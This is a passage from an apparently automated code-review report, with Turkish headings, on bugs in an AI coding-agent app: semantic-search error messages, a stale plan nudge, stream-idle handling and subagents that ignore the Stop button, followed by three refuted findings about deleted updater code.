if (hits.length === 0) return { content: unavailable('not-built'), isError: true };
```
where `unavailable('not-built')` is the fixed sentence at semantic-search.ts:37-41: "search_code found no index for this workspace — it has not been built yet. Use search_files with a regex instead, and mention to the user that indexing the workspace in Settings would make concept searches work." Nothing distinguishes an empty index from a populated one that matched nothing. `VectorStore.count()` (vector-store.ts:340) answers e
**Nasıl patlar:** The workspace is indexed. The direct-OpenAI key is absent, so the embedder path is skipped or throws and the closure falls through to `store.searchLexical(query, limit)` (agent.ts:2665). `searchLexical` drops every chunk scoring zero (`if (score <= 0) continue`, vector-store.ts:311) and splits the query on non-word characters keeping only terms longer than two characters. The model asks the question the tool advertises — "where are uploads validated" against a codebase whose function is `attachm
**Taslak:** Widen the closure to return `{mode, hits, indexed}` (from `vectorStore.count() > 0`). Keep `unavailable('not-built')` + `isError` only when `indexed` is false; when the index is populated return a non-error result that says so — "no block matched \"<query>\"; the index holds N chunks. Try different words, or search_files for the literal string" — plus, when `mode === 'text'`, the note that only terms were matched.

### The open-plan nudge fires on later, unrelated user turns because `this.plan` outlives the run while `planNudged` is reset per run.  ·  medium / efor small
`src/main/agent/agent.ts:1133`
**Kanıt:** ```ts
if (
  stopReason === 'end_turn' &&
  !this.planNudged &&
  !this.abortRequested &&
  this.plan
) {
  const open = openSteps(this.plan);
  if (open.length > 0) { this.planNudged = true; … continue; }
}
```
`runLoop`'s per-run reset block sets `this.planNudged = false` (agent.ts:787) but never touches `this.plan`. `this.plan` is written only by a successful `update_plan` (agent.ts:2846-2854) and is not cleared by `reset()` (agent.ts:605-616) either. The nudge text asserts something about the turn that just ran: "[plan] You called attempt_completion, but your plan still has N steps not com
**Nasıl patlar:** Turn 1: "add cursor pagination to /orders". The model calls `update_plan` with four steps, does the work, and ends with two still marked `pending` — a routine omission for a weaker model, and the whole reason this nudge exists. The nudge fires once, the model finishes, and again does not send a closing `update_plan`, so `this.plan` ends the run holding two open steps. Turn 2 is unrelated: "teşekkürler, şimdi README'ye bir satır ekle". The model adds the line and closes. `planNudged` is false aga
**Taslak:** Tie the nudge to the run that wrote the plan: record the run in which `this.plan` was last set (a counter or the run's start timestamp) and require it to equal the current run before nudging; the stale list can still feed `planProgress()`/`PlanDock`, which are descriptive rather than steering. Clearing `this.plan` in `reset()` is worth doing regardless.

### A stream that idles before the first chunk kills the run outright — no retry, no failover — although nothing was produced that a retry could duplicate.  ·  medium / efor medium
`src/main/agent/agent.ts:2033`
**Kanıt:** ```ts
if (streamIdledOut) {
  this.emit({
    type: 'error',
    message:
      `Stopped — model stopped responding (no stream data for ${Math.round(STREAM_IDLE_MS / 1000)}s). ` +
      'The provider or connection stalled. Retry, or switch the model/server.',
  });
  return 'stream-idle';
}
```
The watchdog is armed *before* the first chunk (`armIdleWatchdog()` at agent.ts:1632, immediately before `for await`), so this also fires on a slow time-to-first-token. The check sits above the failover branch (agent.ts:2072-2092), so a configured fallback provider is never consulted, and `runLoop` has 
**Nasıl patlar:** A queued free-tier OpenRouter route or a cold Ollama Cloud model — the two providers this install actually uses — takes longer than 120 s to emit its first token. `textParts`, `thinkingParts` and `toolUses` are all empty, so re-streaming is exactly as safe as the pre-stream retry `streamWithRetry` already performs, and a provider failover is safe for the same reason. Instead the run ends, the user resends the message by hand, and the entire prompt prefix plus history is billed again from scratch
**Taslak:** In the `streamIdledOut` branch, check whether anything arrived (`textParts.length + thinkingParts.length + toolUses.length === 0`). If nothing did, treat it like a retryable pre-stream error: re-arm and re-stream once (bounded by a per-run counter alongside `failoverDone`), then fall through to `this.deps.failover()` before emitting the error. If output had already begun, keep today's behaviour — salvage it the way the `MidStreamError` branch does at agent.ts:2051 rather than dropping the turn.

### Agent.abort() never reaches a running new_task child, so pressing Stop leaves a subagent streaming and writing files for up to five more minutes while the parent's turn stays pending.  ·  high / efor medium
`src/main/tools/subagent-tools.ts:145`
**Kanıt:** ```ts
const result = await mgr.dispatch(rawType.trim(), prompt.trim(), model, ctx.currentToolUseId);
```
`ctx.signal` — the turn's `AbortSignal`, wired at agent.ts:2617 — is never passed. `SubagentManager.dispatch` builds the child's own controller and watches only its own 5-minute timer (`const timeoutController = new AbortController(); const timer = setTimeout(…, this.timeoutMs)`, subagent-manager.ts:249-253), and it hands the child `deps = {...parentDeps}` with no link back to the parent's abort. `Agent.abort()` (agent.ts:542-554) sets `abortRequested`, clears the steering queue and fires `
**Nasıl patlar:** In agent mode the model dispatches `new_task {subagent_type:"implementer", prompt:"…"}`. The user sees it start and presses Stop. `abort()` emits `aborted`, but the parent is parked on `await runOrReuse(tu)` inside the batch loop (agent.ts:1946), which is parked on `mgr.dispatch`, which is parked on the child's own `sendMessage`. The child keeps streaming, keeps calling `write_to_file`, and its diffs auto-apply because `bypass-permissions` is this app's default mode — so the workspace continues 
**Taslak:** Thread the turn's signal into dispatch: give `SubagentManager.dispatch` an optional `signal`, pass `ctx.signal` from `newTaskTool.execute`, and inside `dispatch` add `signal.addEventListener('abort', () => { agent.abort(); }, {once: true})` next to the existing timeout wiring so the child stops with its parent and `dispatch` returns an "aborted with the parent turn" result. For the eager path, drop `new_task` from `isEagerSafe` (it is the one eager-safe call with side effects and a multi-minute 

## 3) Çürütme — kill öncesi yetişen 3

- refuted=true — The finding describes the tree as it was BEFORE HEAD. Every anchor it cites is already deleted by the current HEAD commit, `c72f4c28 refactor(updater): the post-update changelog was deleted in favour of the site, and left its plumbing behind` — whose message and diffstat (10 files, 149 deletions) ar
- refuted=true — No user sequence reaches this code, because the code is not there. The finding describes the tree before HEAD.

1. The cited line does not exist. `src/main/ipc/updater.ts` is 15 lines end to end and registers exactly four handlers — `Check`, `Download`, `InstallNow`, `GetState` (src/main/ipc/updater
- refuted=true — Refuted twice over: the shelving is documented and reasoned, and the plumbing the finding describes no longer exists at HEAD.

1. The decision is written down in a commit and a module doc-comment. HEAD is `c72f4c28 refactor(updater): the post-update changelog was deleted in favour of the site, and l